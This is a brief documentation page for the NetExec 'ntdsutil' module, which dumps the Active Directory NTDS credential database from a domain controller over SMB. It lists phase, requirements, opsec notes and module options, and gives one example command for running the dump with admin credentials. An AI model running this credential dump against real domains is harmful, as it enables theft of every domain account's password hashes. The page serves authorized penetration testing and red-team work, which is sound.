# ntdsutil

`Admin-tier` · protocols: `smb` · category: Credential Dumping

Dump NTDS with ntdsutil

- **Phase:** `credential-access`
- **Requires:** admin-cred-dc
- **Produces:** ntds

## Opsec

Runs ntdsutil.exe remotely via exec method; generates a VSS snapshot.

## Notes

NTDS dump using the built-in ntdsutil IFM method as an alternative to --ntds.

## Module options

```text
Dump NTDS with ntdsutil
Module by @zblurx

DIR_RESULT  Local dir to write ntds dump. If specified, the local dump will not be deleted after parsing
```

## Example

```bash
nxc smb <target> -u user -p pass -M ntdsutil
```

Source: `nxc/modules/ntdsutil.py` (179 lines)